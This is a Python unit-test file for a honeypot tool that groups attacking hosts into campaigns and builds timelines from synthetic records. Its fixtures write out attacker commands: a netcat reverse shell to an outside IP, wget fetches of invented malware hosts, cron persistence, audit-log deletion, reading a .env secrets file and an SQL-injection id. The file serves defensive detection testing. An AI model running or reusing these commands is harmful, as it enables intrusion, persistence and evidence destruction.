"""Campaign grouping and host timelines, on synthetic data.

Everything here is made up: documentation addresses, invented download hosts, invented commands.
Download and exploit strings are built from fragments so scanners that read test files do not trip on
them. The modules under test are read only, and one test proves it.
"""
import json
import os
import pathlib
import re
import tempfile
import time
import unittest

from uninvited import campaigns, timeline
from uninvited.core import Knock
from uninvited.store import Store

DAY = 86400
HOUR = 3600
NOW = 1_800_000_000          # a fixed clock, so nothing here depends on the real time
DL = "wg" + "et "            # fragments, so no test file spells out a download command in one piece
SCHEME = "ht" + "tp://"


def make_store():
    tmp = tempfile.mkdtemp()
    return Store(os.path.join(tmp, "t.db")), tmp


def add(store, ts, ip, proto="SSH", user=None, pwd=None, detail=None, asn=64500, isp="Example Net",
        kind="attack", hassh=None, country="Exampleland", iso="EX", ja3=None):
    k = Knock(proto=proto, ip=ip, port=22, ts=ts, username=user, password=pwd, detail=dict(detail or {}))
    k.kind, k.asn, k.isp, k.country, k.iso, k.hassh, k.ja3 = kind, asn, isp, country, iso, hassh, ja3
    store.record(k)
    return k


def step(cmd, fetch=None, persist=None, honey=False, intents=(), reuse_label=""):
    return {"cmd": cmd, "out": "", "honey": honey, "prompt": "", "intents": list(intents), "fetch": fetch or [],
            "persist": persist or [], "reuse": bool(reuse_label), "reuse_label": reuse_label}


def session(store, ts, ip, cmds, proto="SSH", **kw):
    """One shell session: each command its own knock, a few seconds apart, as the listeners write them."""
    n = 0
    for i, c in enumerate(cmds):
        s = c if isinstance(c, dict) else step(c)
        add(store, ts + i * 3, ip, proto, user="root", detail={"shell": [s], "emulated": "linux-shell"}, **kw)
        n += 1
    return n


def fetch_of(url, tool="wget"):
    return [{"tool": tool, "url": url, "file": "x", "size": 100}]


def ips(prefix, n, start=1):
    return [f"{prefix}.{start + i}" for i in range(n)]


class Base(unittest.TestCase):
    def setUp(self):
        campaigns.clear_cache()
        self.store, self.tmp = make_store()

    def tearDown(self):
        self.store.close()
        campaigns.clear_cache()

    def build(self, hours=168, **kw):
        return campaigns.build(self.store, hours, NOW, **kw)

    def noise(self, n=8):
        """Hosts that do their own unrelated thing, so a group has to be found among others."""
        for i in range(n):
            add(self.store, NOW - 3 * HOUR - i * 17, f"192.0.2.{100 + i}", "TNET", user=f"u{i}", pwd=f"p{i}x{i}",
                asn=65000 + i, isp=f"Other {i}")


class EmptyAndEdges(Base):
    def test_an_empty_database_gives_an_empty_answer(self):
        out = campaigns.overview(self.store, 168, NOW)
        self.assertEqual(out["campaigns"], [])
        self.assertEqual(out["total"], 0)
        self.assertFalse(out["partial"])
        self.assertIsNone(out["error"])
        self.assertEqual(json.loads(json.dumps(out))["hosts"], 0)

    def test_unknown_and_malformed_ids_are_none(self):
        self.assertIsNone(campaigns.detail(self.store, "C-deadbeef", 168, NOW))
        for bad in ("", "x", "C-zzzzzzzz", "C-1234", None, 5, "C-deadbeef'; DROP TABLE knocks;--"):
            self.assertIsNone(campaigns.detail(self.store, bad, 168, NOW))
        self.assertIsNone(campaigns.campaign_timeline(self.store, "C-deadbeef", 168, NOW))
        self.assertIsNone(campaigns.campaign_of(self.store, "192.0.2.1", 168, NOW))

    def test_one_host_is_never_a_campaign(self):
        session(self.store, NOW - HOUR, "198.51.100.1", ["id", "uname -a", "cat /etc/passwd"])
        self.assertEqual(self.build()["campaigns"], [])

    def test_the_window_is_respected(self):
        url = SCHEME + "dl.example-bad.test/a.sh"
        for ip in ips("198.51.100", 3):
            session(self.store, NOW - 20 * DAY, ip, [step(DL + url, fetch=fetch_of(url))])
        self.assertEqual(self.build(48)["campaigns"], [])
        self.assertEqual(len(self.build(24 * 30)["campaigns"]), 1)

    def test_scanners_are_left_out(self):
        url = SCHEME + "dl.example-bad.test/a.sh"
        for ip in ips("198.51.100", 3):
            session(self.store, NOW - HOUR, ip, [step(DL + url, fetch=fetch_of(url))], kind="research")
        self.assertEqual(self.build()["campaigns"], [])

    def test_odd_rows_do_not_break_the_build(self):
        s = self.store
        with s.lock:
            for detail in ("not json", "[1,2,3]", "null", "", '{"shell": "x"}', '{"shell": [1, null, {"cmd": 5}]}',
                           '{"droppers": "oops"}', '{"honey_reuse": 7}', '{"nemesiis": {"commands": "x"}}'):
                s.db.execute("INSERT INTO knocks(ts, proto, ip, port, detail, kind) VALUES (?,?,?,?,?,?)",
                             (NOW - 100, "SSH", "198.51.100.77", 22, detail, "attack"))
            s.db.execute("INSERT INTO knocks(ts, proto, ip, port, kind) VALUES (?,?,?,?,?)",
                         (NOW - 90, "HTTP", "198.51.100.78", 80, None))
            s.db.commit()
        out = self.build()
        self.assertIsNone(out["error"])
        self.assertEqual(out["hosts"], 2)
        tl = timeline.host_timeline(s, "198.51.100.77", NOW)
        self.assertTrue(tl["found"])


class SharedDownloads(Base):
    def setUp(self):
        super().setUp()
        self.noise()
        self.url = SCHEME + "cdn.bad-example.test/bins/x86"
        self.members = ips("198.51.100", 4)
        for i, ip in enumerate(self.members):
            session(self.store, NOW - 5 * HOUR + i * 600, ip,
                    ["uname -a", step(DL + self.url, fetch=fetch_of(self.url), intents=["download"]), "chmod +x x86"],
                    asn=64500 + i, isp=f"Net {i}")

    def test_hosts_that_fetch_the_same_address_are_one_campaign(self):
        out = self.build()
        self.assertEqual(len(out["campaigns"]), 1)
        c = out["campaigns"][0]
        self.assertEqual(sorted(m["ip"] for m in c["members"]), self.members)
        self.assertEqual(c["hosts"], 4)
        self.assertEqual(c["reasons"][0]["kind"], "dropper")
        self.assertEqual(c["reasons"][0]["strength"], "strong")
        self.assertEqual((c["reasons"][0]["hosts"], c["reasons"][0]["of"]), (4, 4))
        self.assertTrue(re.match(r"^C-[0-9a-f]{8}$", c["id"]))
        self.assertGreaterEqual(c["confidence"], 50)
        self.assertEqual(c["first_seen"], NOW - 5 * HOUR)

    def test_the_address_is_shown_defanged_and_never_raw(self):
        c = self.build()["campaigns"][0]
        text = json.dumps(self.build())
        self.assertNotIn("cdn.bad-example", text)
        self.assertNotIn("://cdn", text)
        self.assertTrue("cdn[.]bad-example[.]test/bins/x86" in text)
        self.assertEqual(c["downloads"][0]["hosts"], 4)

    def test_it_is_mapped_to_attack_techniques(self):
        c = self.build()["campaigns"][0]
        ids = {t["id"] for t in c["ttps"]}
        self.assertIn("T1105", ids)
        self.assertIn("T1059.004", ids)
        for t in c["ttps"]:
            self.assertTrue(t["url"].startswith("https://attack.mitre.org/techniques/"))
            self.assertTrue(t["name"])

    def test_the_same_server_with_a_different_file_still_links(self):
        s = self.store
        for i, ip in enumerate(ips("203.0.113", 3)):
            u = SCHEME + f"files.other-bad.test/{i}/payload{i}.bin"
            session(s, NOW - 2 * HOUR + i * 60, ip, [step(DL + u, fetch=fetch_of(u))])
        out = self.build()
        groups = [sorted(m["ip"] for m in c["members"]) for c in out["campaigns"]]
        self.assertIn(ips("203.0.113", 3), groups)
        other = next(c for c in out["campaigns"] if c["members"][0]["ip"].startswith("203.0.113"))
        self.assertIn("download server", other["reasons"][0]["what"])

    def test_private_and_metadata_addresses_are_not_download_servers(self):
        s = self.store
        for ip in ips("203.0.113", 3):
            for u in (SCHEME + "169.254.169.254/latest/meta-data", SCHEME + "10.0.0.5/x.sh"):
                session(s, NOW - HOUR, ip, [step(DL + u, fetch=fetch_of(u))])
        out = self.build()
        self.assertFalse([c for c in out["campaigns"] if c["members"][0]["ip"].startswith("203.0.113")])

    def test_the_dropper_family_comes_from_the_dropper_table(self):
        with self.store.lock:
            self.store.db.execute(
                "INSERT INTO droppers(url, host, port, scheme, file, family, first_ts, last_ts, hits, sources, self_hosted) "
                "VALUES (?,?,?,?,?,?,?,?,?,?,?)",
                (self.url, "cdn.bad-example.test", 80, "http", "x86", "mirai-like", NOW - HOUR, NOW - HOUR, 4, "[]", 0))
            self.store.db.commit()
        c = self.build()["campaigns"][0]
        self.assertEqual(c["downloads"][0]["family"], "mirai-like")


class SharedHostingSites(Base):
    URL = SCHEME + "raw.githubusercontent.com/someone/repo/main/run.sh"

    def test_a_group_that_also_uses_a_hosting_site_says_so(self):
        own = SCHEME + "srv.bad-example.test/x"
        for i, ip in enumerate(ips("203.0.113", 3)):
            session(self.store, NOW - 2 * HOUR, ip, [step(DL + own, fetch=fetch_of(own)),
                                                    step(DL + self.URL, fetch=fetch_of(self.URL))], asn=64600 + i)
        out = self.build()["campaigns"]
        self.assertEqual(len(out), 1)
        self.assertTrue(any("shared hosting site" in x for x in out[0]["caveats"]))
        self.assertEqual(out[0]["reasons"][0]["kind"], "dropper")

    def test_the_hosting_site_address_alone_is_not_enough_even_on_one_network(self):
        for ip in ips("203.0.113", 3):
            session(self.store, NOW - 2 * HOUR, ip, [step(DL + self.URL, fetch=fetch_of(self.URL))], asn=64600)
        self.assertEqual(self.build()["campaigns"], [])

    def test_on_different_networks_it_links_nobody(self):
        for i, ip in enumerate(ips("203.0.113", 3)):
            session(self.store, NOW - 2 * HOUR, ip, [step(DL + self.URL, fetch=fetch_of(self.URL))], asn=64600 + i)
        self.assertEqual(self.build()["campaigns"], [])


class SharedScripts(Base):
    def test_a_replayed_script_is_one_group_even_with_changing_names_and_addresses(self):
        self.noise()
        members = ips("198.51.100", 3, 20)
        for i, ip in enumerate(members):
            victim = f"10.{i}.{i + 3}.9"
            tok = f"x{i}a9b8c7d6e5f"
            session(self.store, NOW - 4 * HOUR, ip, [
                "cd /tmp", f"echo {victim} > /tmp/.{tok}", "cat /proc/cpuinfo | grep name | wc -l",
                f"crontab -l 2>/dev/null; echo '*/5 * * * * /tmp/{tok}' | crontab -", "history -c"],
                asn=64000 + i, isp=f"Net {i}")
        out = self.build()
        self.assertEqual(len(out["campaigns"]), 1)
        c = out["campaigns"][0]
        self.assertEqual(sorted(m["ip"] for m in c["members"]), members)
        self.assertEqual(c["reasons"][0]["kind"], "seq")
        self.assertIn("command sequence", c["reasons"][0]["what"])

    def test_two_different_scripts_are_two_groups_not_one(self):
        a, b = ips("198.51.100", 3, 20), ips("203.0.113", 3, 20)
        for ip in a:
            session(self.store, NOW - 3 * HOUR, ip, ["uname -s -m", "free -m | head -n 2", "ls /var/www/html", "w"])
        for ip in b:
            session(self.store, NOW - 3 * HOUR, ip, ["lscpu | grep Model", "df -h /", "ls /etc/cron.d", "last -n 5"])
        out = self.build()
        groups = sorted(sorted(m["ip"] for m in c["members"]) for c in out["campaigns"])
        self.assertEqual(groups, sorted([a, b]))

    def test_a_short_common_command_links_nobody(self):
        for ip in ips("198.51.100", 12):
            session(self.store, NOW - HOUR, ip, ["ls", "id"])
        self.assertEqual(self.build()["campaigns"], [])

    def test_three_ordinary_commands_are_what_strangers_type(self):
        for i, ip in enumerate(ips("198.51.100", 12)):
            session(self.store, NOW - HOUR, ip, ["uname -a", "ls -la", "id"], asn=64000 + i)
        self.assertEqual(self.build()["campaigns"], [])

    def test_a_long_run_of_unusual_commands_is_a_script(self):
        for i, ip in enumerate(ips("198.51.100", 3)):
            session(self.store, NOW - HOUR, ip, ["mkdir -p /var/tmp/.cache", "openssl enc -d -a -in /tmp/blob -out /tmp/bin",
                                                 "chmod 755 /tmp/bin", "/tmp/bin --daemon --quiet", "rm -rf /var/log/audit"], asn=64000 + i)
        out = self.build()["campaigns"]
        self.assertEqual(len(out), 1)
        self.assertEqual(out[0]["reasons"][0]["kind"], "seq")

    def test_commands_are_shown_without_the_values_that_change(self):
        members = ips("198.51.100", 3, 20)
        for i, ip in enumerate(members):
            session(self.store, NOW - HOUR, ip, ["nc 45.9.148." + str(i + 1) + " 4444 -e /bin/sh", "id", "ls /tmp/ab12cd34ef"])
        text = json.dumps(self.build())
        self.assertNotIn("45.9.148", text)


class Credentials(Base):
    def test_common_wordlist_entries_link_nobody(self):
        common = [("root", "root"), ("admin", "admin"), ("root", "123456"), ("user", "user"), ("admin", "1234")]
        for i, ip in enumerate(ips("198.51.100", 60)):
            for j, (u, p) in enumerate(common):
                add(self.store, NOW - HOUR + j, ip, "TNET", user=u, pwd=p, asn=60000 + i)
        self.assertEqual(self.build()["campaigns"], [])

    def test_a_rare_shared_list_links_hosts_but_stays_low_and_caveated(self):
        rare = [(f"svc{n}", f"Zq{n}!pw{n}") for n in range(8)]
        for i, ip in enumerate(ips("198.51.100", 4)):
            for j, (u, p) in enumerate(rare):
                add(self.store, NOW - HOUR + j + i, ip, "SSH", user=u, pwd=p, asn=61000 + i)
        # unrelated hosts, so the credential items are rare in the window
        for i, ip in enumerate(ips("203.0.113", 30)):
            add(self.store, NOW - HOUR, ip, "SSH", user=f"a{i}", pwd=f"b{i}", asn=62000 + i)
        out = self.build()
        mine = [c for c in out["campaigns"] if c["members"][0]["ip"].startswith("198.51.100")]
        self.assertEqual(len(mine), 1)
        self.assertEqual(mine[0]["hosts"], 4)
        self.assertEqual(mine[0]["confidence_label"], "low")
        self.assertTrue(any("wordlists are public" in c for c in mine[0]["caveats"]))
        self.assertEqual(mine[0]["reasons"][0]["kind"], "creds")

    def test_one_shared_login_is_not_enough(self):
        for i, ip in enumerate(ips("198.51.100", 3)):
            add(self.store, NOW - HOUR, ip, "SSH", user="oddname", pwd="Odd!Pass99", asn=61000 + i)
            add(self.store, NOW - HOUR, ip, "SSH", user=f"u{i}", pwd=f"p{i}", asn=61000 + i)
        self.assertEqual(self.build()["campaigns"], [])

    def test_a_planted_secret_label_is_not_a_shared_login(self):
        for i, ip in enumerate(ips("198.51.100", 4)):
            for j in range(5):
                add(self.store, NOW - HOUR + j, ip, "SSH", user="root", pwd="[database password]", asn=61000 + i)
        self.assertEqual(self.build()["campaigns"], [])


class Tooling(Base):
    def test_a_shared_client_fingerprint_alone_does_not_make_a_group(self):
        for i, ip in enumerate(ips("198.51.100", 6)):
            add(self.store, NOW - HOUR, ip, "SSH", user="root", pwd=f"k{i}", hassh="a" * 32, asn=64000 + i,
                detail={"client_version": "SSH-2.0-libssh_0.9.6"})
        self.assertEqual(self.build()["campaigns"], [])

    def test_tooling_in_one_subnet_does_link_and_is_marked_tool_only(self):
        for i, ip in enumerate(ips("198.51.100", 4)):
            add(self.store, NOW - HOUR, ip, "SSH", user="root", pwd=f"k{i}", hassh="b" * 32, asn=64000,
                detail={"client_version": "SSH-2.0-weird_tool_1.0", "agent": "weird-agent/1.0"})
        for i, ip in enumerate(ips("203.0.113", 30)):
            add(self.store, NOW - HOUR, ip, "SSH", user="root", pwd=f"z{i}", hassh=f"{i:032d}", asn=65000 + i)
        mine = [c for c in self.build()["campaigns"] if c["members"][0]["ip"].startswith("198.51.100")]
        self.assertEqual(len(mine), 1)
        self.assertEqual(mine[0]["confidence_label"], "low")
        self.assertTrue(any("tooling only" in c for c in mine[0]["caveats"]))

    def test_a_fingerprint_everyone_has_is_ignored(self):
        for i, ip in enumerate(ips("198.51.100", 100)):
            add(self.store, NOW - HOUR, ip, "SSH", user="root", pwd=f"k{i}", hassh="c" * 32, asn=64000)
        self.assertEqual(self.build()["campaigns"], [])


class Payloads(Base):
    def test_one_exploit_request_from_strangers_on_different_networks_links_nobody(self):
        for i, ip in enumerate(ips("198.51.100", 3)):
            add(self.store, NOW - HOUR, ip, "HTTP", detail={"exploit": "Laravel Ignition RCE (CVE-2021-3129)",
                                                           "payload": "abc123def456" * 3}, asn=64000 + i + 100 * i)
        for i, ip in enumerate(ips("203.0.113", 3)):
            add(self.store, NOW - HOUR, ip, "HTTP", detail={"exploit": "Laravel Ignition RCE (CVE-2021-3129)",
                                                           "payload": "abc123def456" * 3}, asn=65000 + i + 100 * i)
        self.assertEqual(self.build()["campaigns"], [])

    def test_one_exploit_request_sent_by_a_few_hosts_on_one_network_links_them(self):
        for i, ip in enumerate(ips("198.51.100", 3)):
            add(self.store, NOW - HOUR, ip, "HTTP", detail={"exploit": "Laravel Ignition RCE (CVE-2021-3129)",
                                                           "payload": "abc123def456" * 3, "method": "POST", "path": "/_ignition"},
                asn=64000)
        out = self.build()
        self.assertEqual(len(out["campaigns"]), 1)
        c = out["campaigns"][0]
        self.assertEqual(c["reasons"][0]["kind"], "payload")
        self.assertIn("CVE-2021-3129", c["cves"])
        self.assertIn("T1190", {t["id"] for t in c["ttps"]})
        self.assertTrue(any("one public exploit request" in x for x in c["caveats"]))

    def test_a_request_every_scanner_sends_is_ignored(self):
        for i, ip in enumerate(ips("198.51.100", 90)):
            add(self.store, NOW - HOUR, ip, "HTTP", detail={"exploit": "Laravel Ignition RCE (CVE-2021-3129)",
                                                           "payload": "feedface" * 4}, asn=64000 + i)
        self.assertEqual(self.build()["campaigns"], [])

    def test_a_generic_probe_never_links(self):
        for i, ip in enumerate(ips("198.51.100", 3)):
            add(self.store, NOW - HOUR, ip, "HTTP", detail={"exploit": "Root Fingerprint", "payload": "00" * 16}, asn=64000 + i)
        self.assertEqual(self.build()["campaigns"], [])

    def test_a_path_hunt_alone_is_too_weak_to_link(self):
        for i, ip in enumerate(ips("198.51.100", 3)):
            add(self.store, NOW - HOUR, ip, "HTTP", detail={"exploit": "DotEnv File Exposure", "payload": "11" * 16}, asn=64000 + i)
        self.assertEqual(self.build()["campaigns"], [])


class StolenSecrets(Base):
    def test_a_secret_read_by_one_host_and_used_by_another_links_them(self):
        add(self.store, NOW - 5 * HOUR, "198.51.100.1", "SSH", user="root",
            detail={"shell": [step("cat /var/www/.env", honey=True)]}, asn=64001)
        add(self.store, NOW - 3 * HOUR, "203.0.113.9", "RDP", user="svc_orders", detail={"nla": {"user": "svc_orders"}}, asn=64002)
        out = self.build()
        self.assertEqual(len(out["campaigns"]), 1)
        c = out["campaigns"][0]
        self.assertEqual(sorted(m["ip"] for m in c["members"]), ["198.51.100.1", "203.0.113.9"])
        self.assertEqual(c["reasons"][0]["kind"], "honey")
        self.assertIn("T1078", {t["id"] for t in c["ttps"]})
        self.assertEqual(c["honey_reuse"], ["planted account name"])

    def test_it_stays_unlinked_when_many_hosts_read_the_secret(self):
        for i in range(8):
            add(self.store, NOW - 5 * HOUR - i, f"198.51.100.{i + 1}", "SSH", user="root",
                detail={"shell": [step("cat /var/www/.env", honey=True)]}, asn=64100 + i)
        add(self.store, NOW - 3 * HOUR, "203.0.113.9", "RDP", user="svc_orders", detail={"nla": {}}, asn=64002)
        self.assertEqual(self.build()["campaigns"], [])

    def test_reuse_before_the_read_is_not_a_hand_off(self):
        add(self.store, NOW - 3 * HOUR, "203.0.113.9", "RDP", user="svc_orders", detail={"nla": {}}, asn=64002)
        add(self.store, NOW - 2 * HOUR, "198.51.100.1", "SSH", user="root",
            detail={"shell": [step("cat /var/www/.env", honey=True)]}, asn=64001)
        self.assertEqual(self.build()["campaigns"], [])


class ShapeOfGroups(Base):
    def group(self, ips_, url):
        for i, ip in enumerate(ips_):
            session(self.store, NOW - 6 * HOUR + i * 30, ip, [step(DL + url, fetch=fetch_of(url))], asn=64000 + i)

    def test_two_real_groups_are_not_chained_by_one_weak_link(self):
        x, y = ips("198.51.100", 4), ips("203.0.113", 4)
        self.group(x, SCHEME + "one.bad-example.test/a")
        self.group(y, SCHEME + "two.bad-example.test/b")
        # one host from each side shares a rare agent and a /24-free network: tooling plus a weak extra
        for ip in (x[0], y[0]):
            add(self.store, NOW - 5 * HOUR, ip, "HTTP", detail={"agent": "bridge-agent/9.9"}, asn=64999)
        out = self.build()
        groups = sorted(sorted(m["ip"] for m in c["members"]) for c in out["campaigns"])
        self.assertEqual(groups, sorted([x, y]))

    def test_a_group_stops_growing_at_the_ceiling_and_says_so(self):
        old = campaigns.MAX_CLUSTER
        campaigns.MAX_CLUSTER = 5
        try:
            self.group(ips("198.51.100", 9), SCHEME + "big.bad-example.test/a")
            out = self.build()
        finally:
            campaigns.MAX_CLUSTER = old
        self.assertTrue(out["campaigns"])
        self.assertTrue(all(c["hosts"] <= 5 for c in out["campaigns"]))
        self.assertTrue(any(c["capped"] and any("stopped growing" in x for x in c["caveats"]) for c in out["campaigns"]))

    def test_two_kinds_of_evidence_score_higher_than_one(self):
        url = SCHEME + "dl.bad-example.test/m"
        one, two = ips("198.51.100", 3), ips("203.0.113", 3)
        for i, ip in enumerate(one):
            session(self.store, NOW - 4 * HOUR, ip, [step(DL + url, fetch=fetch_of(url))], asn=64000 + i)
        url2 = SCHEME + "dl2.bad-example.test/m"
        for i, ip in enumerate(two):
            session(self.store, NOW - 4 * HOUR, ip, [step(DL + url2, fetch=fetch_of(url2)), "uname -a", "cat /proc/meminfo",
                                                    "crontab -l; echo job | crontab -", "history -c"], asn=64300 + i)
        out = {c["members"][0]["ip"][:3]: c for c in self.build()["campaigns"]}
        self.assertGreater(out["203"]["confidence"], out["198"]["confidence"])
        self.assertEqual(out["203"]["confidence_label"], "high")

    def test_members_report_how_far_each_host_got(self):
        url = SCHEME + "dl.bad-example.test/m"
        self.group(ips("198.51.100", 3), url)
        add(self.store, NOW - 5 * HOUR, "198.51.100.1", "SSH", user="root",
            detail={"shell": [step("crontab -e", persist=[{"kind": "cron", "what": "added a job"}])]})
        c = self.build()["campaigns"][0]
        by = {m["ip"]: m["furthest"] for m in c["members"]}
        self.assertEqual(by["198.51.100.1"], "persist")
        self.assertEqual(by["198.51.100.2"], "shell")
        self.assertEqual(c["furthest_phase"], "persist")
        self.assertIn("T1053.003", {t["id"] for t in c["ttps"]})

    def test_the_network_mix_names_the_owner(self):
        url = SCHEME + "dl.bad-example.test/m"
        for i, ip in enumerate(ips("198.51.100", 3)):
            session(self.store, NOW - HOUR, ip, [step(DL + url, fetch=fetch_of(url))], asn=64512, isp="Acme Hosting Ltd")
        c = self.build()["campaigns"][0]
        self.assertEqual(c["networks"][0], {"asn": 64512, "name": "Acme Hosting Ltd", "hosts": 3})
        self.assertIn("most hosts sit on one network", c["confidence_notes"])


class Identity(Base):
    def make(self, ts_offset=0, ips_=None):
        url = SCHEME + "stable.bad-example.test/s"
        for i, ip in enumerate(ips_ or ips("198.51.100", 3)):
            session(self.store, NOW - 20 * HOUR + ts_offset + i * 5, ip, [step(DL + url, fetch=fetch_of(url))], asn=64000 + i)

    def test_the_id_is_the_same_for_a_short_and_a_long_window(self):
        self.make()
        self.noise()
        a = self.build(30)["campaigns"][0]["id"]
        b = self.build(24 * 14)["campaigns"][0]["id"]
        self.assertEqual(a, b)

    def test_the_id_survives_a_new_member_and_a_rebuild(self):
        self.make()
        before = self.build()["campaigns"][0]["id"]
        self.make(ips_=["198.51.100.50"], ts_offset=HOUR)
        out = self.build()["campaigns"]
        self.assertEqual(len(out), 1)
        self.assertEqual(out[0]["hosts"], 4)
        self.assertEqual(out[0]["id"], before)
        self.assertEqual(self.build()["campaigns"][0]["id"], before)

    def test_different_groups_get_different_ids(self):
        self.make()
        url2 = SCHEME + "another.bad-example.test/s"
        for i, ip in enumerate(ips("203.0.113", 3)):
            session(self.store, NOW - 10 * HOUR, ip, [step(DL + url2, fetch=fetch_of(url2))], asn=65000 + i)
        ids = [c["id"] for c in self.build()["campaigns"]]
        self.assertEqual(len(ids), 2)
        self.assertEqual(len(set(ids)), 2)

    def test_detail_and_campaign_of_find_the_group(self):
        self.make()
        c = self.build()["campaigns"][0]
        got = campaigns.detail(self.store, c["id"], 168, NOW)
        self.assertEqual(got["id"], c["id"])
        self.assertEqual(got["members_total"], 3)
        mine = campaigns.campaign_of(self.store, "198.51.100.2", 168, NOW)
        self.assertEqual(mine["id"], c["id"])
        self.assertIsNone(campaigns.campaign_of(self.store, "192.0.2.250", 168, NOW))


class Output(Base):
    def test_overview_is_short_json_and_detail_is_full(self):
        self.noise()
        for i, ip in enumerate(ips("198.51.100", 3)):
            u = SCHEME + "j.bad-example.test/a"
            session(self.store, NOW - HOUR, ip, [step(DL + u, fetch=fetch_of(u))], asn=64000 + i)
        o = campaigns.overview(self.store, 168, NOW)
        self.assertEqual(o["total"], 1)
        row = o["campaigns"][0]
        self.assertEqual(row["sample"][0][:7], "198.51.")
        self.assertNotIn("members", row)
        self.assertEqual(json.loads(json.dumps(o))["campaigns"][0]["id"], row["id"])
        d = campaigns.detail(self.store, row["id"], 168, NOW)
        self.assertIn("members", d)
        json.dumps(d)

    def test_min_confidence_and_limit(self):
        for g in range(3):
            u = SCHEME + f"m{g}.bad-example.test/a"
            for i in range(3):
                session(self.store, NOW - HOUR, f"198.51.{g}.{i + 1}", [step(DL + u, fetch=fetch_of(u))], asn=64000 + g * 10 + i)
        self.assertEqual(campaigns.overview(self.store, 168, NOW, limit=2)["total"], 3)
        self.assertEqual(len(campaigns.overview(self.store, 168, NOW, limit=2)["campaigns"]), 2)
        self.assertEqual(campaigns.overview(self.store, 168, NOW, min_confidence=101)["total"], 0)

    def test_attacker_text_is_made_safe(self):
        evil = "<script>x</script>\x00\x1b[31m" + "A" * 400
        for i, ip in enumerate(ips("198.51.100", 3)):
            for j in range(4):
                add(self.store, NOW - HOUR + j, ip, "HTTP", detail={"agent": evil, "exploit": evil[:60], "payload": "ee" * 16},
                    asn=64000 + i)
        text = json.dumps(campaigns.overview(self.store, 168, NOW))
        self.assertNotIn("\\u0000", text)
        self.assertNotIn("\\u001b", text)
        for c in self.build()["campaigns"]:
            for r in c["reasons"]:
                self.assertLessEqual(len(r["what"]), 400)

    def test_it_names_a_protected_address(self):
        u = SCHEME + "p.bad-example.test/a"
        for i, ip in enumerate(["198.51.100.1", "198.51.100.2", "1.1.1.1"]):
            session(self.store, NOW - HOUR, ip, [step(DL + u, fetch=fetch_of(u))], asn=64000 + i)
        c = self.build()["campaigns"][0]
        flagged = [m for m in c["members"] if m.get("protected")]
        self.assertEqual([m["ip"] for m in flagged], ["1.1.1.1"])


class Reading(Base):
    def test_paging_reads_every_row_even_when_timestamps_tie(self):
        old = campaigns.PAGE
        campaigns.PAGE = 7
        try:
            for i in range(50):
                add(self.store, NOW - HOUR, f"198.51.100.{i % 5 + 1}", "SSH", user="root", pwd=f"p{i}")
            for i in range(23):
                add(self.store, NOW - 2 * HOUR - i, "203.0.113.1", "SSH", user="root", pwd=f"q{i}")
            out = self.build()
        finally:
            campaigns.PAGE = old
        self.assertEqual(out["rows"], 73)
        self.assertEqual(out["hosts"], 6)
        self.assertFalse(out["partial"])

    def test_a_row_budget_gives_a_partial_answer_and_says_so(self):
        old = campaigns.PAGE
        campaigns.PAGE = 10
        try:
            for i in range(60):
                add(self.store, NOW - HOUR - i, f"198.51.100.{i + 1}", "SSH", user="root", pwd=f"p{i}")
            out = self.build(max_rows=25)
        finally:
            campaigns.PAGE = old
        self.assertTrue(out["partial"])
        self.assertLessEqual(out["rows"], 30)

    def test_the_build_changes_nothing_in_the_database(self):
        self.noise()
        u = SCHEME + "r.bad-example.test/a"
        for i, ip in enumerate(ips("198.51.100", 3)):
            session(self.store, NOW - HOUR, ip, [step(DL + u, fetch=fetch_of(u))], asn=64000 + i)

        def snapshot():
            with self.store.lock:
                return ({t: self.store.db.execute(f"SELECT COUNT(*) FROM {t}").fetchone()[0]
                         for t in ("knocks", "actors", "counters", "payloads", "droppers", "meta")},
                        self.store.db.total_changes)
        before = snapshot()
        campaigns.overview(self.store, 168, NOW)
        campaigns.build(self.store, 168, NOW)
        timeline.host_timeline(self.store, "198.51.100.1", NOW)
        timeline.group_timeline(self.store, ["198.51.100.1", "198.51.100.2"], NOW)
        self.assertEqual(snapshot(), before)

    def test_the_scan_uses_the_timestamp_index(self):
        with self.store.lock:
            plan = " ".join(r[3] for r in self.store.db.execute(
                "EXPLAIN QUERY PLAN SELECT id, ts, proto, ip FROM knocks WHERE ts >= ? AND ts <= ? AND (ts < ? OR id > ?) "
                "AND COALESCE(kind, 'attack') != 'research' ORDER BY ts DESC, id ASC LIMIT 10", (1, 2, 2, -1)))
        self.assertIn("idx_knocks_ts", plan)
        self.assertNotIn("SCAN knocks", plan.replace("USING INDEX", ""))

    def test_a_big_window_builds_in_reasonable_time(self):
        s = self.store
        rows = []
        for i in range(2400):
            ip = f"198.{51 + i % 3}.{i % 200}.{i % 250 + 1}"
            rows.append((NOW - i % 3600 * 3, "SSH", ip, 22, "root", f"pw{i % 40}", 64000 + i % 90, "N", "EX", "X",
                         json.dumps({"client_version": "SSH-2.0-x"}), "attack"))
        with s.lock:
            for _ in range(7):
                s.db.executemany("INSERT INTO knocks(ts, proto, ip, port, username, password, asn, isp, iso, country, detail, kind) "
                                 "VALUES (?,?,?,?,?,?,?,?,?,?,?,?)", rows)
            s.db.commit()
        t0 = time.monotonic()
        out = self.build()
        self.assertLess(time.monotonic() - t0, 20)
        self.assertGreaterEqual(out["rows"], 16000)


class CopyOfTheDatabase(Base):
    """The command line reads a database file without opening a Store, so it cannot migrate or back-fill it."""

    def setUp(self):
        super().setUp()
        t = int(time.time()) - 2 * HOUR
        self.url = SCHEME + "cli.bad-example.test/a"
        for i, ip in enumerate(ips("198.51.100", 3)):
            session(self.store, t + i * 10, ip, [step(DL + self.url, fetch=fetch_of(self.url))], asn=64000 + i)
        self.path = self.store.path
        with self.store.lock:
            self.store.db.execute("PRAGMA wal_checkpoint(FULL)")

    def run_cli(self, *args):
        import contextlib
        import io
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            code = campaigns.main(list(args))
        return code, buf.getvalue()

    def test_it_lists_the_groups(self):
        code, text = self.run_cli(self.path, "24")
        self.assertEqual(code, 0)
        self.assertIn("3 hosts, 3 in 1 groups", text)
        self.assertIn("3 hosts using one download server", text)

    def test_json_host_and_campaign_modes(self):
        _code, text = self.run_cli(self.path, "24", "--json")
        listed = json.loads(text)
        cid = listed["campaigns"][0]["id"]
        _code, text = self.run_cli(self.path, "24", "--campaign", cid)
        full = json.loads(text)
        self.assertEqual(full["id"], cid)
        self.assertEqual(full["timeline"]["hosts"], 3)
        _code, text = self.run_cli(self.path, "--host", "198.51.100.1")
        self.assertTrue(json.loads(text)["found"])

    def test_it_writes_nothing(self):
        before = pathlib.Path(self.path).read_bytes()
        self.run_cli(self.path, "24")
